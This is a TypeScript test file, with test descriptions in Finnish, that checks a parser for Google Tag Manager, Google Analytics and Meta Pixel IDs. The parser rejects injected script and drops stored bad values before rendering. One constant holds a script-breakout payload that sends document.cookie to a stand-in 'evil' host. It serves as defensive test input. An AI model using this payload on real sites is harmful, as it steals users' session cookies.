import { describe, expect, test } from "vitest";
import { parseAnalyticsIds, safeAnalyticsIds } from "./analytics-ids";

const BREAKOUT = "');document.location='https://evil/'+document.cookie;('";

describe("parseAnalyticsIds", () => {
  test("hyväksyy ja siistii tunnetut muodot", () => {
    expect(
      parseAnalyticsIds({
        googleTagManagerId: " gtm-abc123 ",
        googleAnalyticsId: "G-1J3WFE74E4",
        metaPixelId: "123456789012345",
      }),
    ).toEqual({
      ids: {
        googleTagManagerId: "GTM-ABC123",
        googleAnalyticsId: "G-1J3WFE74E4",
        metaPixelId: "123456789012345",
      },
    });
  });

  test.each(["googleTagManagerId", "googleAnalyticsId", "metaPixelId"] as const)(
    "hylkää skriptistä karkaavan arvon: %s",
    (key) => {
      expect(parseAnalyticsIds({ [key]: BREAKOUT }).error).toBeTruthy();
    },
  );

  test("tyhjä arvo poistaa tunnisteen, puuttuva avain ei koske siihen", () => {
    expect(parseAnalyticsIds({ metaPixelId: "", googleAnalyticsId: undefined })).toEqual({
      ids: { metaPixelId: "", googleAnalyticsId: undefined },
    });
  });
});

describe("safeAnalyticsIds", () => {
  test("pudottaa vanhat virheelliset arvot renderöinnistä", () => {
    expect(safeAnalyticsIds({ metaPixelId: BREAKOUT, googleAnalyticsId: "G-ABCD1234" })).toEqual({
      googleAnalyticsId: "G-ABCD1234",
    });
    expect(safeAnalyticsIds(null)).toEqual({});
  });
});
